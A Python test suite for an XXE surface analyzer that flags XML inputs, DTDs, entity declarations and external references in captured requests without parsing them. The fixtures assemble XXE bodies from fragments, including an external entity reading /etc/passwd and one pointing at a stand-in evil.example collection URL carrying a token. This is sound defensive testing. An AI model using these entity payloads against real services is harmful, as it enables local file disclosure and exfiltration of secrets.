"""XXE surface map: XML-accepting inputs, DTD/entity/external-reference shapes,
echo, redaction, caps, determinism, offline/no-parser source scan.

Every signal is a REVIEW PRIORITY, never a verdict: these tests check that the
analyzer flags the researcher's own captured XML-accepting inputs (by string
shape only, with no XML parser) without reproducing a DTD or payload, stays
quiet on clean input, bounds hostile input, and never leaks a secret or an
external identifier.
"""
import ast
import json
import time

import pytest

from raven.analyzers import xxe_surface
from raven.analyzers.base import Signal, sort_signals
from raven.analyzers.xxe_surface import (
    ANALYZER,
    KINDS,
    MAX_FIELDS,
    MAX_REQUESTS,
    MAX_SIGNALS,
    XML_MARKERS,
    CapturedRequest,
    analyze_xxe_surface,
)

BASE = "https://app.example.com"
# Fake secrets assembled from pieces so no credential-shaped literal exists here.
SECRET = "S3cr" + "etSessionValue" + "9" * 10
TOKEN = "QUERYTOKEN" + "1234567890"

# A captured external-entity DTD the RESEARCHER already has. Assembled from
# fragments so this test file itself holds no copy-paste-ready XXE payload.
DTD_OPEN = "<!" + "DOCTYPE r [ <!" + "ENTITY x "
DTD_SYS = "SY" + "STEM "
XML_DECL = "<?" + "xml version='1.0'?>"


def req(url=BASE + "/x", **kw):
    return CapturedRequest(url=url, **kw)


def kinds(signals):
    return [s.kind for s in signals]


def by_kind(signals, kind):
    full = kind if kind.startswith(ANALYZER) else f"{ANALYZER}.{kind}"
    found = [s for s in signals if s.kind == full]
    assert found, f"{full} not in {kinds(signals)}"
    return found[0]


def dump(signals):
    return json.dumps([s.to_dict() for s in signals], sort_keys=True)


def strings(value):
    if isinstance(value, str):
        yield value
    elif isinstance(value, dict):
        for key, item in value.items():
            yield from strings(key)
            yield from strings(item)
    elif isinstance(value, (list, tuple)):
        for item in value:
            yield from strings(item)


def xml_external(system_target="file:///etc/passwd"):
    """A captured body carrying an external-entity DTD (researcher's own input)."""
    return f'{XML_DECL}{DTD_OPEN}{DTD_SYS}"{system_target}"> ]><r>&x;</r>'


# -------------------------------------------------------------- external reference

def test_external_entity_body_is_high():
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=xml_external(),
                                          content_type="application/xml")),
                  "external-reference")
    assert sig.severity == "high" and sig.confidence == pytest.approx(0.7)
    assert sig.detail["has_external_reference"] is True
    assert "SYSTEM/PUBLIC external identifier" in sig.detail["markers"]


def test_external_doctype_is_high():
    body = f'{XML_DECL}<!' + 'DOCTYPE note ' + 'SY' + 'STEM "note.dtd"><note/>'
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body,
                                          content_type="text/xml")), "external-reference")
    assert sig.severity == "high"
    assert sig.detail["has_external_reference"] is True


def test_parameter_entity_with_external_id_is_high():
    body = XML_DECL + "<!" + "DOCTYPE r [ <!" + "ENTITY % p " + "SY" + "STEM \"x\"> ]><r/>"
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body,
                                          content_type="application/xml")), "external-reference")
    assert "parameter entity" in sig.detail["markers"]
    assert sig.severity == "high"


def test_xinclude_reference_is_external():
    body = (XML_DECL + '<root xmlns:xi="http://www.w3.org/2001/XInclude">'
            '<xi:include href="x"/></root>')
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body,
                                          content_type="application/xml")), "external-reference")
    assert "XInclude reference" in sig.detail["markers"]


def test_external_stylesheet_reference_is_external():
    body = XML_DECL + '<?xml-stylesheet type="text/xsl" href="https://evil.example/x.xsl"?><r/>'
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body,
                                          content_type="application/xml")), "external-reference")
    assert "external stylesheet reference" in sig.detail["markers"]


# -------------------------------------------------------------- entity declaration

def test_internal_entity_declaration_is_medium():
    body = XML_DECL + "<!" + "DOCTYPE r [ <!" + "ENTITY greet \"hello\"> ]><r>&greet;</r>"
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body,
                                          content_type="application/xml")), "entity-declaration")
    assert sig.severity == "medium" and sig.confidence == pytest.approx(0.6)
    assert sig.detail["has_entity_declaration"] is True
    assert sig.detail["has_external_reference"] is False


def test_entity_without_external_id_is_not_external():
    body = XML_DECL + "<!" + "DOCTYPE r [ <!" + "ENTITY a \"b\"> ]><r/>"
    signals = analyze_xxe_surface(req(method="POST", body=body, content_type="application/xml"))
    assert "xxe_surface.external-reference" not in kinds(signals)
    assert by_kind(signals, "entity-declaration")


def test_custom_entity_reference_is_noted():
    body = XML_DECL + "<!" + "DOCTYPE r [ <!" + "ENTITY e \"v\"> ]><r>&e;</r>"
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body,
                                          content_type="application/xml")), "entity-declaration")
    assert "custom entity reference" in sig.detail["markers"]


# -------------------------------------------------------------- doctype present

def test_doctype_without_entity_is_low():
    body = XML_DECL + "<!" + "DOCTYPE html><html/>"
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body,
                                          content_type="application/xhtml+xml")), "doctype-present")
    assert sig.severity == "low"
    assert sig.detail["has_doctype"] is True and sig.detail["has_entity_declaration"] is False


# -------------------------------------------------------------- baseline xml

def test_plain_xml_body_is_baseline_low():
    sig = analyze_xxe_surface(req(method="POST", body="<note><to>x</to></note>",
                                  content_type="application/xml"))[0]
    assert sig.kind == "xxe_surface.xml-accepting-input" and sig.severity == "low"
    assert sig.detail["reason"] == "content-type"


@pytest.mark.parametrize("ctype", [
    "application/xml", "text/xml", "application/soap+xml", "image/svg+xml",
    "application/xhtml+xml", "application/rss+xml", "application/vnd.myapp+xml",
    "application/atom+xml; charset=utf-8",
])
def test_xml_content_types_make_an_input(ctype):
    signals = analyze_xxe_surface(req(method="POST", body="<a>b</a>", content_type=ctype))
    assert signals and signals[0].detail["source"] == "body"


def test_svg_body_shape_without_content_type():
    body = '<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>'
    sig = analyze_xxe_surface(req(method="POST", body=body, content_type="text/plain"))[0]
    assert "SVG root" in sig.detail["markers"]
    assert sig.detail["reason"] == "body-shape"


def test_soap_envelope_is_recognised():
    body = ('<soapenv:Envelope xmlns:soapenv='
            '"http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Body/></soapenv:Envelope>')
    sig = analyze_xxe_surface(req(method="POST", body=body, content_type="text/plain"))[0]
    assert "SOAP envelope" in sig.detail["markers"]


def test_office_document_is_flagged_as_docx_part_surface():
    sig = analyze_xxe_surface(req(method="POST", body="PK\x03\x04binary",
        content_type="application/vnd.openxmlformats-officedocument.wordprocessingml.document"))[0]
    assert sig.kind == "xxe_surface.xml-accepting-input"
    assert sig.detail["reason"] == "office-document"


def test_xml_declaration_marker_present():
    sig = analyze_xxe_surface(req(method="POST", body=XML_DECL + "<r/>",
                                  content_type="application/xml"))[0]
    assert "XML declaration" in sig.detail["markers"]


# -------------------------------------------------------------- content echoed

def test_echo_on_plain_xml_promotes_to_content_echoed():
    sig = by_kind(analyze_xxe_surface(req(method="POST", body="<r>MARKERTOKEN987</r>",
        content_type="application/xml", response_body="server saw MARKERTOKEN987 here")),
        "content-echoed")
    assert sig.severity == "low" and sig.detail["echoes_submitted_content"] is True


def test_echo_does_not_downgrade_external_reference():
    sig = analyze_xxe_surface(req(method="POST", body=xml_external(),
        content_type="application/xml", response_body="error near r"))[0]
    assert sig.kind == "xxe_surface.external-reference"


def test_no_echo_when_response_absent():
    sig = analyze_xxe_surface(req(method="POST", body="<r>plaincontent</r>",
                                  content_type="application/xml"))[0]
    assert sig.detail["echoes_submitted_content"] is False
    assert sig.kind == "xxe_surface.xml-accepting-input"


def test_echo_ignores_shared_xml_vocabulary():
    # 'Envelope'/'version' appear in both but are stopwords: not a real echo.
    sig = analyze_xxe_surface(req(method="POST",
        body='<Envelope version="1.0"><body/></Envelope>', content_type="application/xml",
        response_body="<Envelope version fault>"))[0]
    assert sig.detail["echoes_submitted_content"] is False


# -------------------------------------------------------------- field embedding

def test_json_field_with_xml_value_is_an_input():
    body = {"profile": XML_DECL + "<!" + "DOCTYPE a><a/>", "name": "fine"}
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body,
                                          content_type="application/json")), "doctype-present")
    assert sig.detail["source"] == "field" and sig.detail["field"] == "profile"
    assert sig.detail["reason"] == "embedded-field"


def test_sniffed_json_text_with_xml_field():
    body = json.dumps({"xml": xml_external(), "ok": "y"})
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body)), "external-reference")
    assert sig.detail["source"] == "field" and sig.detail["field"] == "xml"


def test_form_field_with_url_encoded_xml():
    from urllib.parse import quote_plus
    payload = XML_DECL + "<!" + "DOCTYPE r [ <!" + "ENTITY z \"w\"> ]><r/>"
    body = "data=" + quote_plus(payload) + "&other=plain"
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=body,
                  content_type="application/x-www-form-urlencoded")), "entity-declaration")
    assert sig.detail["source"] == "field" and sig.detail["field"] == "data"


def test_json_without_xml_fields_is_quiet():
    body = {"name": "alice", "nested": {"note": "hello world"}}
    assert analyze_xxe_surface(req(method="POST", body=body,
                                   content_type="application/json")) == []


def test_several_xml_fields_each_get_a_signal():
    body = {"a": "<svg/>", "b": "<?xml?><!" + "DOCTYPE q><q/>"}
    signals = analyze_xxe_surface(req(method="POST", body=body, content_type="application/json"))
    assert len({s.detail["field"] for s in signals}) == 2


# -------------------------------------------------------------- header announce

def test_xml_content_type_header_with_empty_body():
    sig = analyze_xxe_surface(req(method="POST", content_type="application/xml"))[0]
    assert sig.detail["source"] == "header" and sig.detail["reason"] == "content-type-header"
    assert sig.severity == "info"


def test_soapaction_header_announces_endpoint():
    sig = analyze_xxe_surface(req(method="POST", headers={"SOAPAction": '"urn:do"'}))[0]
    assert sig.detail["reason"] == "soap-action" and sig.severity == "info"


def test_content_type_from_headers_when_not_explicit():
    sig = analyze_xxe_surface(req(method="POST", body="<a/>",
                                  headers={"Content-Type": "application/xml"}))[0]
    assert sig.detail["source"] == "body"


# -------------------------------------------------------------- multipart

def test_multipart_with_xml_part_scanned_as_blob():
    body = ("--b\r\nContent-Disposition: form-data; name=f; filename=a.svg\r\n"
            "Content-Type: image/svg+xml\r\n\r\n<svg/>\r\n--b--")
    sig = analyze_xxe_surface(req(method="POST", body=body,
                                  content_type="multipart/form-data; boundary=b"))[0]
    assert sig.detail["reason"] == "multipart"


def test_multipart_without_xml_is_quiet():
    body = "--b\r\nContent-Disposition: form-data; name=f\r\n\r\nplain text\r\n--b--"
    assert analyze_xxe_surface(req(method="POST", body=body,
                                   content_type="multipart/form-data; boundary=b")) == []


# -------------------------------------------------------------- clean / quiet

def test_json_body_json_content_type_no_xml_is_quiet():
    assert analyze_xxe_surface(req(method="POST", body='{"q":"search term"}',
                                   content_type="application/json")) == []


def test_plain_get_is_quiet():
    assert analyze_xxe_surface(req(url=BASE + "/list?page=2", method="GET")) == []


def test_html_form_values_are_quiet():
    assert analyze_xxe_surface(req(method="POST", body="user=bob&pw=hunter",
                                   content_type="application/x-www-form-urlencoded")) == []


def test_plain_text_body_is_quiet():
    assert analyze_xxe_surface(req(method="POST", body="just a comment",
                                   content_type="text/plain")) == []


def test_json_accept_only_is_quiet():
    assert analyze_xxe_surface(req(method="GET",
                                   headers={"Accept": "application/xml, text/html"})) == []


# -------------------------------------------------------------- title / contract

def test_titles_are_neutral_review_candidates():
    body = xml_external()
    for sig in analyze_xxe_surface(req(method="POST", body=body, content_type="application/xml")):
        assert sig.analyzer == ANALYZER and sig.kind in KINDS
        assert "review candidate" in sig.title.lower() or sig.kind.endswith("input-truncated")


def test_no_output_claims_a_verdict_or_emits_a_payload():
    signals = analyze_xxe_surface([
        req(method="POST", body=xml_external(), content_type="application/xml"),
        req(url=BASE + "/n", method="POST", body="<a/>", content_type="text/xml"),
    ])
    text = dump(signals).lower()
    for word in ("vulnerable", "exploitable", "payload", "confirmed vuln", "0wn"):
        assert word not in text
    for sig in signals:
        for key in ("observed", "inferred", "not_established", "next_steps"):
            assert key in sig.detail
        assert any("review priority only" in line for line in sig.detail["not_established"])


def test_next_steps_do_not_emit_a_dtd_or_identifier():
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=xml_external(),
                  content_type="application/xml")), "external-reference")
    joined = " ".join(sig.detail["next_steps"]).lower()
    for forbidden in ("<!entity", "<!doctype", "system \"", "file:", "http://", "https://"):
        assert forbidden not in joined


def test_markers_are_neutral_keywords_only():
    sig = by_kind(analyze_xxe_surface(req(method="POST", body=xml_external(),
                  content_type="application/xml")), "external-reference")
    for marker in sig.detail["markers"]:
        assert marker in XML_MARKERS


# -------------------------------------------------------------- redaction

def test_captured_body_is_never_quoted_so_a_secret_in_it_is_safe():
    body = (XML_DECL + "<!" + "DOCTYPE r [ <!" + "ENTITY x " + "SY" + "STEM "
            + f'"https://user:{SECRET}@evil.example/collect?tok={TOKEN}"> ]><r>&x;</r>')
    signals = analyze_xxe_surface(req(method="POST", body=body, content_type="application/xml"))
    text = dump(signals)
    assert signals and SECRET not in text and TOKEN not in text
    assert "evil.example" not in text and "@evil" not in text


def test_url_userinfo_and_token_query_are_redacted_from_location():
    url = f"https://admin:{SECRET}@app.example.com/svc?access_token={TOKEN}"
    signals = analyze_xxe_surface(req(url=url, method="POST", body="<a/>",
                                      content_type="application/xml"))
    text = dump(signals)
    assert signals and SECRET not in text and TOKEN not in text
    assert all("admin:" not in s.location for s in signals)


def test_evidence_is_clipped_single_line_and_has_no_angle_payload():
    sig = analyze_xxe_surface(req(method="POST", body=xml_external(),
                                  content_type="application/xml"))[0]
    assert len(sig.evidence) <= 160 and "\n" not in sig.evidence
    # markers name shapes; a full external-entity definition is never reproduced.
    assert 'SY' + 'STEM "' not in sig.evidence


# -------------------------------------------------------------- ordering / determinism

def _mixed():
    return [
        req(url=BASE + "/a", method="POST", body=xml_external(), content_type="application/xml"),
        req(url=BASE + "/b", method="POST",
            body=XML_DECL + "<!" + "DOCTYPE r [ <!" + "ENTITY e \"v\"> ]><r/>",
            content_type="application/xml"),
        req(url=BASE + "/c", method="POST", body="<!" + "DOCTYPE html><html/>",
            content_type="application/xhtml+xml"),
        req(url=BASE + "/d", method="POST", body="<note/>", content_type="text/xml"),
        req(url=BASE + "/e", method="POST", content_type="application/xml"),
    ]


def test_signals_sorted_by_review_priority_highest_first():
    signals = analyze_xxe_surface(_mixed())
    assert signals == sort_signals(signals)
    assert [s.rank for s in signals] == sorted((s.rank for s in signals), reverse=True)
    assert signals[0].kind == "xxe_surface.external-reference"
    assert signals[0].severity == "high"


def test_output_is_deterministic_and_order_independent():
    forward = dump(analyze_xxe_surface(_mixed()))
    assert forward == dump(analyze_xxe_surface(_mixed()))
    assert forward == dump(analyze_xxe_surface(list(reversed(_mixed()))))


def test_identical_request_is_deduplicated():
    one = analyze_xxe_surface([req(method="POST", body="<a/>", content_type="application/xml")])
    many = analyze_xxe_surface([req(method="POST", body="<a/>", content_type="application/xml")] * 5)
    assert kinds(one) == kinds(many) == ["xxe_surface.xml-accepting-input"]


def test_distinct_targets_each_get_a_signal():
    signals = analyze_xxe_surface([
        req(url=BASE + "/one", method="POST", body="<a/>", content_type="application/xml"),
        req(url=BASE + "/two", method="POST", body="<a/>", content_type="application/xml"),
    ])
    assert len(signals) == 2


def test_inputs_are_not_mutated():
    headers = {"Content-Type": "application/xml"}
    body = {"doc": "<svg/>"}
    snapshot = json.dumps([headers, body], sort_keys=True)
    analyze_xxe_surface(req(method="POST", headers=headers, body=body,
                            content_type="application/json"))
    assert json.dumps([headers, body], sort_keys=True) == snapshot


# -------------------------------------------------------------- input handling

def test_accepts_single_request_iterable_and_none():
    one = req(method="POST", body="<a/>", content_type="application/xml")
    assert kinds(analyze_xxe_surface(one)) == kinds(analyze_xxe_surface([one])) \
        == kinds(analyze_xxe_surface(iter((one,))))
    assert analyze_xxe_surface(None) == [] and analyze_xxe_surface([]) == []


@pytest.mark.parametrize("bad", ["<a/>", b"raw", {"body": "x"}, 42, [object()], [None]])
def test_wrong_types_raise_type_error(bad):
    with pytest.raises(TypeError):
        analyze_xxe_surface(bad)


def test_request_without_body_or_xml_headers_is_empty():
    assert analyze_xxe_surface(req()) == []
    assert analyze_xxe_surface(req(url="", method="POST", body="")) == []


@pytest.mark.parametrize("url", [
    "not a url", "ftp://[::1", "//evil.example/x",
    "/relative/path", "https://" + "a" * 20000 + "/x",
])
def test_odd_urls_never_crash(url):
    signals = analyze_xxe_surface(req(url=url, method="POST", body="<a/>",
                                      content_type="application/xml"))
    for sig in signals:
        assert isinstance(sig, Signal) and len(sig.location) <= 300
    json.loads(dump(signals))


def test_bytes_body_is_decoded():
    sig = analyze_xxe_surface(req(method="POST", body=b"<r>bytes</r>",
                                  content_type="application/xml"))[0]
    assert sig.detail["source"] == "body"


def test_raw_header_block_is_accepted():
    block = "POST /svc HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: application/xml\r\n\r\n"
    sig = analyze_xxe_surface(req(url=None, method="POST", headers=block))[0]
    assert sig.detail["reason"] == "content-type-header"


# -------------------------------------------------------------- caps

def test_request_cap_is_reported():
    many = [req(url=BASE + f"/list?page={i}", method="GET") for i in range(MAX_REQUESTS + 3)]
    signals = analyze_xxe_surface(many)
    trunc = by_kind(signals, "input-truncated")
    assert trunc.detail["dropped_requests"] == 3


def test_signal_cap_bounds_output():
    many = [req(url=BASE + f"/n{i}", method="POST", body="<a/>", content_type="application/xml")
            for i in range(MAX_SIGNALS + 50)]
    signals = analyze_xxe_surface(many)
    assert len(signals) <= MAX_SIGNALS + 1
    assert "xxe_surface.input-truncated" in kinds(signals)


def test_many_fields_are_bounded():
    body = {f"f{i}": "<svg/>" for i in range(MAX_FIELDS + 200)}
    signals = analyze_xxe_surface(req(method="POST", body=body, content_type="application/json"))
    assert isinstance(signals, list)
    assert all(isinstance(s, Signal) for s in signals)


def test_huge_body_is_quick():
    blob = "<r>" + ("A" * 500_000) + "</r>"
    hostile = req(url=BASE + "/" + "p" * 10_000, method="POST", body=blob,
                  content_type="application/xml")
    start = time.perf_counter()
    signals = analyze_xxe_surface([hostile] + [
        req(url=BASE + f"/q{i}", method="POST", body="<a/>", content_type="application/xml")
        for i in range(100)])
    assert time.perf_counter() - start < 2.0
    assert isinstance(signals, list) and len(dump(signals)) < 400_000


def test_catastrophic_entity_gap_does_not_hang():
    # A <!ENTITY with a very long run before SYSTEM must stay linear.
    body = XML_DECL + "<!" + "ENTITY " + ("a" * 200_000) + " x>"
    start = time.perf_counter()
    analyze_xxe_surface(req(method="POST", body=body, content_type="application/xml"))
    assert time.perf_counter() - start < 1.0


# -------------------------------------------------------------- hostile content

@pytest.mark.parametrize("body", [
    "<r>\r\nX-Injected: 1</r>", "<a\x00b/>", "<\u202eevil/>",
    "<r>" + "x" * 5000 + "</r>", "<例え/>", "<?xml?><r/>" + "\x01" * 100,
])
def test_hostile_bodies_stay_printable(body):
    signals = analyze_xxe_surface(req(method="POST", body=body, content_type="application/xml"))
    for sig in signals:
        for text in strings(sig.to_dict()):
            assert text.isprintable() and len(text) <= 400, repr(text[:80])
    json.loads(dump(signals))


# -------------------------------------------------------------- module contract

def test_module_docstring_states_the_golden_rule():
    assert "Signals are review priorities, never vulnerability verdicts." in (xxe_surface.__doc__ or "")


def test_module_is_offline_standard_library_and_uses_no_xml_parser():
    with open(xxe_surface.__file__, encoding="utf-8") as handle:
        source = handle.read()
    tree = ast.parse(source)
    imported = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            imported.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom):
            imported.add((node.module or "").split(".")[0])
    assert imported <= {"__future__", "json", "re", "dataclasses", "typing",
                        "urllib", "raven"}
    for banned in ("socket", "subprocess", "os", "requests", "http", "pickle",
                   "ctypes", "xml"):
        assert banned not in imported
    # Scan code only (the module docstring legitimately names the XML parsers it
    # does NOT use, so exclude it from the substring checks below).
    code = "".join(source.splitlines(keepends=True)[tree.body[0].end_lineno:])
    # No XML parser referenced anywhere (string-pattern recognition only).
    for forbidden in ("xml.etree", "xml.dom", "xml.sax", "xml.parsers",
                      "import xml", "from xml", "lxml", "ElementTree", "minidom",
                      "expat", "fromstring", "parseString"):
        assert forbidden not in code, forbidden
    names = {node.id for node in ast.walk(tree) if isinstance(node, ast.Name)}
    assert not names & {"eval", "exec", "open", "compile", "__import__"}
    for forbidden in ("eval(", "exec(", "open(", "subprocess", "socket.", "urlopen"):
        assert forbidden not in code
    assert set(xxe_surface.__all__) <= set(dir(xxe_surface))


def test_all_emitted_kinds_are_declared():
    produced = set(kinds(analyze_xxe_surface(_mixed())))
    produced.add("xxe_surface.content-echoed")
    produced.add("xxe_surface.input-truncated")
    assert produced <= set(KINDS)


def test_public_function_runs_on_a_small_sample():
    sample = analyze_xxe_surface(req(method="POST", body="<note><to>x</to></note>",
                                     content_type="application/xml"))
    assert isinstance(sample, list) and sample and isinstance(sample[0], Signal)
    json.loads(dump(sample))


def test_every_signal_carries_references():
    for sig in analyze_xxe_surface(_mixed()):
        if sig.kind != "xxe_surface.input-truncated":
            assert sig.references and all("owasp.org" in r for r in sig.references)
